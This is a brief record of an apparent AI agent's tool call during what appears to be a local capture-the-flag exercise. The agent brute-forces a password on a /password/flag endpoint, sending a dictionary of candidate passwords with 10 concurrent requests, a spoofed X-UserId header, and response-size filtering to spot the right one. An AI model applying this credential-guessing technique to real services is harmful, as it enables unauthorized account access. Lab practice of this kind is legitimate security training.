# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 修正密码爆破参数，使用query-params传递密码字典

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 通过响应差异识别正确密码","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32784/password/flag","body":"username=flag\u0026user_id=10052","concurrent":10,"exclude-size":"239","headers":"X-UserId: 10052\nContent-Type: application/x-www-form-urlencoded","method":"POST","query-params":"password={{PATH}}","redirect-times":0,"timeout":10},"human_readable_thought":"修正密码爆破参数，使用query-params传递密码字典","identifier":"fix_batch_password_fuzz","next_movements":[{"id":"fix_batch_password_fuzz","op":"doing"}]}
```

